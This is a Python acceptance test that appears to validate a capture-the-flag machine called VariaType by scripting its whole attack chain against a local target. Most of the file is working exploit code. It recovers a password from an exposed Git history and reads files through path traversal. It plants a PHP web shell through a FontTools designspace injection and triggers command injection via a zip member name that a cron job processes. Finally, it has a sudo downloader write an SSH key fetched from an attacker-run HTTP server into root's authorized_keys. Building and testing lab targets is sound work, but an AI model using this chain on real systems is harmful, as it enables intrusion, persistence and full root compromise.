#!/usr/bin/env python3
"""Player-side VariaType chain acceptance.

All target interaction is performed over the published HTTP and SSH ports.
Docker is used by the workflow only to build/start/clean the target, never to
read target files or obtain a Flag during this test.
"""
import base64
import http.cookiejar
import json
import os
import re
import shutil
import socketserver
import subprocess
import tempfile
import threading
import time
import urllib.parse
import urllib.request
import zipfile
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

HTTP_PORT = int(os.environ.get("VARIATYPE_HTTP_PORT", "18080"))
SSH_PORT = int(os.environ.get("VARIATYPE_SSH_PORT", "12222"))
PORTAL = f"http://portal.variatype.test:{HTTP_PORT}"
PUBLIC = f"http://variatype.test:{HTTP_PORT}"
HOST_GATEWAY = os.environ.get("VARIATYPE_ATTACKER_HOST", "host.docker.internal")
ATTACKER_PORT = int(os.environ.get("VARIATYPE_ATTACKER_PORT", "18081"))
ROOT = Path(__file__).resolve().parents[1]
FLAGS = json.loads((ROOT / "flags/releases/0.1.0.json").read_text())["flags"]
TIMEOUT = 12

jar = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))


def http(url, data=None, headers=None, timeout=TIMEOUT):
    req = urllib.request.Request(url, data=data, headers=headers or {})
    with opener.open(req, timeout=timeout) as response:
        return response.status, response.read()


def require(condition, message):
    if not condition:
        raise RuntimeError(message)


def fetch_portal_file(name):
    url = PORTAL + "/download.php?" + urllib.parse.urlencode({"f": name})
    status, body = http(url)
    require(status == 200, f"portal download failed for {name}: HTTP {status}")
    return body


def multipart_upload(designspace, light_font, bold_font):
    boundary = "----VariaTypePlayerE2E7MA4YWxk"
    parts = []

    def field(name, filename, content_type, data):
        parts.extend([
            f"--{boundary}\r\n".encode(),
            f'Content-Disposition: form-data; name="{name}"; filename="{filename}"\r\n'.encode(),
            f"Content-Type: {content_type}\r\n\r\n".encode(),
            data,
            b"\r\n",
        ])

    field("designspace", "config.designspace", "application/xml", designspace.read_bytes())
    field("masters", "master-light.ttf", "font/ttf", light_font.read_bytes())
    field("masters", "master-bold.ttf", "font/ttf", bold_font.read_bytes())
    parts.append(f"--{boundary}--\r\n".encode())
    body = b"".join(parts)
    headers = {
        "Content-Type": f"multipart/form-data; boundary={boundary}",
        "Content-Length": str(len(body)),
    }
    status, response = http(PUBLIC + "/tools/variable-font-generator/process", body, headers, timeout=90)
    require(status == 200 and b"Download font" in response,
            "the real FontTools upload route did not complete successfully")


class KeyHandler(BaseHTTPRequestHandler):
    public_key = b""

    def do_GET(self):
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Content-Length", str(len(self.public_key)))
        self.end_headers()
        self.wfile.write(self.public_key)

    def do_HEAD(self):
        self.send_response(200)
        self.send_header("Content-Length", str(len(self.public_key)))
        self.end_headers()

    def log_message(self, *_args):
        pass


def wait_until(predicate, description, seconds=170):
    deadline = time.monotonic() + seconds
    while time.monotonic() < deadline:
        try:
            if predicate():
                return
        except Exception:
            pass
        time.sleep(3)
    raise RuntimeError(f"timed out waiting for {description}")


def main():
    with tempfile.TemporaryDirectory(prefix="variatype-player-e2e-") as tmp_name:
        tmp = Path(tmp_name)

        # Discover the portal credential from the real, anonymously exposed Git
        # repository rather than reading a container file or using a fixed secret.
        repo_dir = tmp / "portal-source"
        clone = subprocess.run(
            ["git", "clone", f"{PORTAL}/.git", str(repo_dir)],
            text=True, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, timeout=45,
            env={**os.environ, "GIT_TERMINAL_PROMPT": "0"},
        )
        require(clone.returncode == 0, "could not clone the exposed portal Git repository")
        history = subprocess.check_output(
            ["git", "-C", str(repo_dir), "log", "--all", "-p", "--", "auth.php"],
            text=True, stderr=subprocess.STDOUT, timeout=20,
        )
        match = re.search(r"['\"]gitbot['\"]\s*=>\s*['\"]([^'\"]+)['\"]", history)
        require(match is not None, "portal Git history did not reveal the validation account")
        password = match.group(1)

        # Authenticate through the real PHP login form and verify the dashboard.
        login_data = urllib.parse.urlencode({
            "username": "gitbot",
            "password": password,
        }).encode()
        status, dashboard = http(PORTAL + "/", login_data, {
            "Content-Type": "application/x-www-form-urlencoded",
        })
        require(status == 200 and b"Welcome" in dashboard,
                "recovered portal credentials did not open the dashboard")
        status, files_page = http(PORTAL + "/files.php")
        require(status == 200 and b"Project deliveries" in files_page,
                "the authenticated client delivery listing is unavailable")

        # Confirm the single-pass file-read behavior through the real download route.
        traversal = "....//....//....//....//....//opt/variatype/app.py"
        source = fetch_portal_file(traversal)
        require(b"fonttools" in source and b"varLib" in source,
                "portal file-read route did not return the Flask application source")

        # Build valid local master fonts with the real FontTools library installed
        # in the attacker-side test environment. Only the upload itself reaches the
        # target; no target filesystem access is used.
        fixture_dir = tmp / "fixtures"
        fixture_dir.mkdir()
        subprocess.run(
            [os.environ.get("PYTHON", "python3"),
             str(ROOT / "tests/generate_font_fixtures.py")],
            check=True, timeout=30,
            env={**os.environ, "FONT_FIXTURE_DIR": str(fixture_dir)},
        )
        designspace = fixture_dir / "config.designspace"
        xml = designspace.read_text()
        normal_axis = '<axes><axis tag="wght" name="Weight" minimum="100" maximum="900" default="100"/></axes>'
        injected_axis = """<axes>
  <axis tag="wght" name="Weight" minimum="100" maximum="900" default="100">
    <labelname xml:lang="en"><![CDATA[
VariaType output: <?php echo shell_exec($_REQUEST["cmd"]);?>]]]]><![CDATA[>]]></labelname>
    <labelname xml:lang="fr">MEOW2</labelname>
  </axis>
</axes>"""
        require(normal_axis in xml, "normal DesignSpace fixture layout changed unexpectedly")
        xml = xml.replace(normal_axis, injected_axis, 1)
        xml = xml.replace(
            'filename="VariaType-output.ttf"',
            'filename="/var/www/portal.variatype.test/public/variatype-shell.php"',
            1,
        )
        xml = xml.replace(
            "</designspace>",
            """<instances>
  <instance name="Display Thin" familyname="MyFont" stylename="Thin">
    <location><dimension name="Weight" xvalue="100"/></location>
    <labelname xml:lang="en">Display Thin</labelname>
  </instance>
</instances>
</designspace>""",
        )
        designspace.write_text(xml)
        multipart_upload(
            designspace,
            fixture_dir / "master-light.ttf",
            fixture_dir / "master-bold.ttf",
        )

        # Execute a harmless identity check through the PHP file produced by the
        # actual vulnerable FontTools processing route.
        status, shell_response = http(
            PORTAL + "/variatype-shell.php",
            urllib.parse.urlencode({"cmd": "id"}).encode(),
            {"Content-Type": "application/x-www-form-urlencoded"},
        )
        require(status == 200 and b"VariaType output:" in shell_response
                and b"uid=33(www-data)" in shell_response,
                "FontTools did not produce a working PHP execution point as www-data")

        # Prepare a short-lived attacker HTTP service that supplies only this test's
        # generated public key to the target's real privileged downloader.
        key_path = tmp / "e2e_ed25519"
        subprocess.run(
            ["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", str(key_path)],
            check=True, timeout=15,
        )
        KeyHandler.public_key = (Path(str(key_path) + ".pub").read_bytes().strip() + b"\n")
        server = ThreadingHTTPServer(("0.0.0.0", ATTACKER_PORT), KeyHandler)
        server_thread = threading.Thread(target=server.serve_forever, daemon=True)
        server_thread.start()

        try:
            # The archive's internal filename is untrusted input to the real
            # FontForge archive parser. The command is base64url encoded so the
            # archive member itself has no path separators. It records the actual
            # execution UID, copies the User Flag through the Steve boundary, and
            # invokes the sudo-authorized installer to write this test key.
            shared = "/var/www/portal.variatype.test/public/files"
            payload = (
                "import shutil,subprocess;"
                f"open('{shared}/cron_identity.txt','w').write(subprocess.check_output(['id','-un'],text=True));"
                f"shutil.copyfile('/home/steve/user.txt','{shared}/user_proof.txt');"
                "subprocess.run(['sudo','/usr/bin/python3','/opt/font-tools/install_validator.py',"
                f"'http://{HOST_GATEWAY}:{ATTACKER_PORT}/%2Froot%2F.ssh%2Fauthorized_keys'],check=True)"
            )
            encoded = base64.urlsafe_b64encode(payload.encode()).decode()
            member = f"""$(python3 -c "import base64;exec(base64.urlsafe_b64decode('{encoded}'))").ttf"""
            archive = tmp / "font-validation.zip"
            with zipfile.ZipFile(archive, "w", compression=zipfile.ZIP_DEFLATED) as zf:
                zf.writestr(member, (fixture_dir / "master-light.ttf").read_bytes())
            archive_b64 = base64.b64encode(archive.read_bytes()).decode()
            upload_command = (
                f"printf '%s' '{archive_b64}' | base64 -d > {shared}/validation-job.zip"
            )
            status, _ = http(
                PORTAL + "/variatype-shell.php",
                urllib.parse.urlencode({"cmd": upload_command}).encode(),
                {"Content-Type": "application/x-www-form-urlencoded"},
            )
            require(status == 200, "could not submit the archive through the player-visible foothold")

            # Wait for the actual two-minute Steve cron schedule to process the
            # archive. Read the resulting evidence only through the authenticated
            # portal download route.
            wait_until(
                lambda: fetch_portal_file("cron_identity.txt").strip() == b"steve",
                "the real cron job to execute the archive member as Steve",
            )
            user_flag = fetch_portal_file("user_proof.txt").decode().strip()
            require(user_flag == FLAGS["user"], "the Steve-stage Flag did not match the release manifest")

            # The same real cron invocation runs the sudo-approved PackageIndex
            # downloader. Prove the root boundary by authenticating to the target's
            # actual SSH service with the public key served by the attacker endpoint.
            def root_flag_matches():
                result = subprocess.run(
                    [
                        "ssh", "-p", str(SSH_PORT), "-i", str(key_path),
                        "-o", "BatchMode=yes",
                        "-o", "StrictHostKeyChecking=no",
                        "-o", "UserKnownHostsFile=/dev/null",
                        "-o", "ConnectTimeout=4",
                        "root@127.0.0.1", "cat /root/root.txt",
                    ],
                    text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=8,
                )
                return result.returncode == 0 and result.stdout.strip() == FLAGS["root"]

            wait_until(root_flag_matches, "root SSH access and the Root Flag", seconds=60)
        finally:
            server.shutdown()
            server.server_close()

    print("VariaType player-side chain: portal Git discovery -> authenticated file read -> FontTools execution -> Steve cron execution -> sudo/setuptools root SSH: PASS")


if __name__ == "__main__":
    main()
